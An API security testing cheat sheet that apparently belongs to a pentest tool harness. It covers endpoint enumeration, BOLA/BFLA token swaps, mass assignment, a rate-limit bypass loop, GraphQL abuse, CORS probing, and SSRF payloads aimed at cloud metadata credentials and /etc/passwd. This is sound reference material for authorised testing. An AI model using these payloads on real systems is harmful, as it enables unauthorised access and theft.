# API Security

## Overview

REST and GraphQL APIs expose business logic directly. Most modern apps' attack surface lives here. Common vulnerabilities map to the OWASP API Top 10 — focus on authorization (BOLA/BFLA), mass assignment, rate-limiting, and schema abuse.

## OWASP API Top 10 (2023) — Quick Reference

| ID | Class | Common signature |
|---|---|---|
| API1 | Broken Object Level Authorization (BOLA) | `/users/123` works for any 123 |
| API2 | Broken Authentication | weak JWT, missing auth on some endpoints |
| API3 | Broken Object Property Level Authorization | hidden fields in responses, mass assignment |
| API4 | Unrestricted Resource Consumption | no rate limit, expensive queries |
| API5 | Broken Function Level Authorization (BFLA) | normal user can call admin endpoints |
| API6 | Server Side Request Forgery | URL fields fetched server-side |
| API7 | Security Misconfiguration | debug endpoints, default creds, verbose errors |
| API8 | Injection | SQLi/NoSQLi/cmdi in API params |
| API9 | Improper Inventory Management | shadow `/v1`, deprecated endpoints |
| API10 | Unsafe Consumption of APIs | trusting upstream API responses |

## Reconnaissance

### Find the API

```bash
# Common paths
gobuster dir -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Likely roots
/api  /api/v1  /api/v2  /v1  /rest  /graphql  /jsonrpc  /rpc  /service
/swagger  /swagger.json  /swagger-ui  /api-docs  /openapi.json  /docs
/.well-known/openapi.json  /actuator  /actuator/mappings (Spring)
```

### Spec Discovery → Mass Endpoint Enumeration

```bash
# Pull and parse OpenAPI/Swagger
curl -s https://target/openapi.json | jq -r '.paths | keys[]'
curl -s https://target/swagger.json | jq -r '.paths | to_entries[] | "\(.value | keys[]) \(.key)"'

# Use api-schema-analyzer tool to map every endpoint, method, and parameter
```

### Wayback / Crawl

```bash
waybackurls target.com | grep -E '/api|/v[0-9]+/' | sort -u
katana -u https://target.com -jc -d 5 | grep -E '\.(json|api)'
hakrawler -url https://target.com -plain
gau target.com | grep -E '\?'
```

## Broken Object Level Authorization (BOLA / IDOR-in-API)

The most common API bug. Test every endpoint that accepts an ID.

```bash
# Pattern: capture victim flow, replay with attacker token
# As user A, fetch your own
curl -H "Authorization: Bearer $TOKEN_A" https://api/orders/501

# As user B, request user A's resource
curl -H "Authorization: Bearer $TOKEN_B" https://api/orders/501
# Expected: 403/404. Bug: 200 with A's data.
```

Variants worth testing:
- Numeric ID swap (`/orders/501` → `502`)
- UUID guess (rare but try predictable UUIDs)
- Username/email in path (`/users/alice` → `/users/admin`)
- Soft delete bypass (`/users/123/deleted` returns the record)
- Method swap (`GET /resource` 403 but `PUT /resource` works)
- Nested ID (`/orgs/1/projects/5` — does org enforcement actually run?)

## Broken Function Level Authorization (BFLA)

```bash
# Map auth requirements per role: capture admin and user requests, diff
# Then send admin endpoints with user token
curl -H "Authorization: Bearer $USER_TOKEN" -X DELETE https://api/admin/users/42
curl -H "Authorization: Bearer $USER_TOKEN" https://api/admin/audit-log
```

Test verb tampering: `GET` usually checked, `OPTIONS`/`HEAD`/`PROPFIND` sometimes not.

## Mass Assignment

```bash
# User-creation endpoint accepts JSON; add unintended fields
curl -X POST https://api/users \
  -H "Content-Type: application/json" \
  -d '{"username":"x","password":"p","email":"x@x","is_admin":true,"role":"admin","verified":true,"balance":99999}'

# User-update endpoint
curl -X PATCH https://api/users/me \
  -H "Authorization: Bearer $T" \
  -d '{"email":"new@x","is_admin":true,"organization_id":"victim-org-id"}'
```

Field discovery:
- Read GET response — every field returned is a candidate for write
- Check OpenAPI schema for fields marked `readOnly` (often enforced only in docs)
- Common admin flags: `is_admin`, `isAdmin`, `role`, `permissions`, `groups`, `verified`, `email_verified`, `kyc_status`, `account_type`

## Excessive Data Exposure

```bash
# Endpoint returns full DB row instead of just needed fields
curl https://api/users/123
# {
#   "id": 123, "username": "alice",
#   "password_hash": "...",     # leaked
#   "stripe_customer_id": "...",  # leaked
#   "internal_notes": "...",      # leaked
# }
```

Always read full response bodies. Filter logic often happens client-side only.

## Rate Limiting Bypasses

```bash
# Header tricks (server trusts forwarded IP)
-H "X-Forwarded-For: 1.2.3.4"
-H "X-Real-IP: 1.2.3.4"
-H "X-Originating-IP: 1.2.3.4"
-H "X-Client-IP: 1.2.3.4"
-H "X-Forwarded-For: 127.0.0.1, 1.2.3.4"   # multi-hop

# Path tricks
/api/login       # rate limited
/api/login/      # not (trailing slash)
/api/Login       # case
/api//login      # double slash
/api/login%20    # encoded space
/api/login?x=1   # benign query param defeats key

# HTTP/2 vs HTTP/1.1 — sometimes counters apply only to one

# Account/IP rotation
for i in {1..1000}; do
  curl -H "X-Forwarded-For: 10.0.0.$((i%254+1))" https://api/login -d "..." &
done
```

## GraphQL-Specific

### Introspection

```bash
# Pull full schema
curl -X POST https://target/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name type{name}}}}}"}'

# If introspection blocked, try field suggestions (typos return suggestions)
{ user(idd: 1) { id } }   # error: did you mean "id"?
```

Use `graphql-scanner` tool for full enumeration including introspection bypass.

### Resource Exhaustion via Nested Queries

```graphql
{ users { friends { friends { friends { friends { id } } } } } }
```

Or batched:

```json
[{"query":"{ ... }"}, {"query":"{ ... }"}, ... 1000 times]
```

### Authorization Per Field

GraphQL often checks auth at the resolver level — fields can leak.

```graphql
{ user(id:1) { id email role passwordHash apiKeys { token } } }
```

### Mutation Abuse

```graphql
mutation { updateUser(id:1, input:{role:"admin"}) { id } }
mutation { transferFunds(from:"victim", to:"attacker", amount:1000) { ok } }
```

## CORS / Origin

```bash
# Reflective Origin = credentials theft
curl -H "Origin: https://attacker.com" -I https://api/me
# Look for: Access-Control-Allow-Origin: https://attacker.com
#           Access-Control-Allow-Credentials: true  ← the kill combo

# Null origin (sandboxed iframes)
curl -H "Origin: null" -I https://api/
```

## SSRF via API URL Fields

```json
POST /api/avatars/import
{ "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/" }

POST /api/webhooks
{ "callback": "http://localhost:6379/" }   // Redis abuse via gopher

POST /api/imports/url
{ "feed": "file:///etc/passwd" }
```

## Tooling Workflow in tester-harness

1. `api-schema-analyzer` against the OpenAPI/Swagger URL — get every endpoint
2. `arjun` against unknown endpoints — find hidden parameters
3. `api-fuzzer` with parameter list + payloads
4. `http-intruder` for targeted parameter sniping
5. `jwt-analyzer` if tokens are JWTs
6. `graphql-scanner` for any GraphQL endpoint
7. `record_vulnerability` for findings

## References

- OWASP API Security Top 10 (2023): https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- PortSwigger API testing: https://portswigger.net/web-security/api-testing
- HackTricks API Pentesting: https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/web-api-pentesting
